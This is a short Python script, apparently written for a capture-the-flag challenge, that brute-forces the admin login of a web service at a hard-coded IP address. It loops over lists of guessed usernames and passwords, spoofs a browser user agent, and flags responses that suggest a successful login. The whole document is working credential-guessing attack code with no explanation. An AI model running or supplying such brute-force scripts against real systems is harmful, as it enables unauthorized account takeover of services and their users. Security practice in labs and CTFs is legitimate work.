import urllib.request, urllib.parse, urllib.error, itertools, time
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
users=["admin","administrator","staff","ops","team","devjr","lumora","admin@lumora.market","staff@lumora.market","help@lumora.market"]
passes=["admin","password","admin123","lumora","lumora123","lumora.market","bypassctf","devjr","staff","secret","changeme","letmein","750","bond750","just_a_decoy_env_keep_digging","production","86400","password123","help@lumora.market"]
tested=0
for u in users:
    for p in passes:
        data=urllib.parse.urlencode({"user":u,"pass":p}).encode()
        r=urllib.request.Request(B+"/api/admin/login", data=data, headers={"User-Agent":UA,"Content-Type":"application/x-www-form-urlencoded"})
        try:
            with urllib.request.urlopen(r, timeout=20) as resp:
                body=resp.read().decode(); code=resp.status
        except urllib.error.HTTPError as e:
            body=e.read().decode(); code=e.code
        except Exception as e:
            time.sleep(1); continue
        tested+=1
        if '"ok":true' in body or 'invalid credentials' not in body:
            print("HIT?",u,p,code,body[:200], flush=True)
print("tested",tested)
